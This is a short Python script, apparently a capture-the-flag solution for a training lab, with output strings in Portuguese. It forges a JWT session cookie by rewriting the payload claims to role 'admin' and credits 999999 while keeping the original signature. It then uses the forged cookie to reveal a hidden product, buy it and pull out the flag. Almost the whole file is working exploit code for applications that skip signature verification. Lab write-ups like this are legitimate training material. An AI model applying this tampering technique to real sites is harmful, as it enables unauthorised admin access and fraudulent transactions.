#!/usr/bin/env python3
"""Demonstrate JWT claim tampering against the TryHeartMe lab only."""

import argparse
import base64
import json
import re
from pathlib import Path
from urllib.request import Request, urlopen


def b64url_decode(value: str) -> bytes:
    return base64.urlsafe_b64decode(value + "=" * (-len(value) % 4))


def b64url_encode(value: bytes) -> str:
    return base64.urlsafe_b64encode(value).decode().rstrip("=")


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="URL da Lab Machine, incluindo porta 5000")
    parser.add_argument("cookie_file", type=Path, help="Arquivo Netscape criado por curl -c")
    args = parser.parse_args()

    token = next(
        line.split("\t")[-1]
        for line in args.cookie_file.read_text().splitlines()
        if not line.startswith("#") and "\ttryheartme_jwt\t" in line
    )
    header, body, signature = token.split(".")
    claims = json.loads(b64url_decode(body))
    print("Claims originais:", claims)
    claims.update(role="admin", credits=999999)
    modified_body = b64url_encode(json.dumps(claims, separators=(",", ":")).encode())
    forged_token = ".".join((header, modified_body, signature))
    headers = {"Cookie": "tryheartme_jwt=" + forged_token}

    for path in ("/", "/product/valenflag"):
        with urlopen(Request(args.target.rstrip("/") + path, headers=headers), timeout=10) as response:
            page = response.read().decode()
            print(path, "HTTP", response.status)
            if path == "/":
                print("Item oculto visível:", "/product/valenflag" in page)
            else:
                print("Compra disponível:", "/buy/valenflag" in page)

    purchase = Request(
        args.target.rstrip("/") + "/buy/valenflag",
        data=b"",
        headers=headers,
        method="POST",
    )
    with urlopen(purchase, timeout=10) as response:
        receipt = response.read().decode()
        print("Recibo:", response.url)
        flags = re.findall(r"THM\{[^}]+\}", receipt)
        print("Flag:", flags[0] if flags else "não encontrada")


if __name__ == "__main__":
    main()
